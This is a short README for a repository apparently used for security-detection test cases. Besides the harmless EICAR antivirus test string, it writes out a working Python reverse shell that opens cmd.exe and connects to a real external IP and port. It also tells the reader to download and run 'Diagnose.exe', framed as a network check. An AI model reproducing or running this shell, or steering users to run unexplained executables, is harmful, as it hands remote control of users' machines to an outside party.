# Verified
Repository used for performing quick testcases

Step 1.
Write/Save the following to a file called "DetectMe.txt" on the local machine's Desktop of the currently logged on user: X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*


Step 2. Write/Save the following to a file called "DetectMe.py" on the local machine's Desktop of the currently logged on user: python.exe -c "import socket,os,threading,subprocess as sp;p=sp.Popen(['cmd.exe'],stdin=sp.PIPE,stdout=sp.PIPE,stderr=sp.STDOUT);s=socket.socket();s.connect(('20.15.254.53',6055));threading.Thread(target=exec,args=(\"while(True):o=os.read(p.stdout.fileno(),1024);s.send(o)\",globals()),daemon=True).start();threading.Thread(target=exec,args=(\"while(True):i=s.recv(1024);os.write(p.stdin.fileno(),i)\",globals())).start()"


Step 3.
Download and run 'Diagnose.exe' to check for any network connectivity issues.
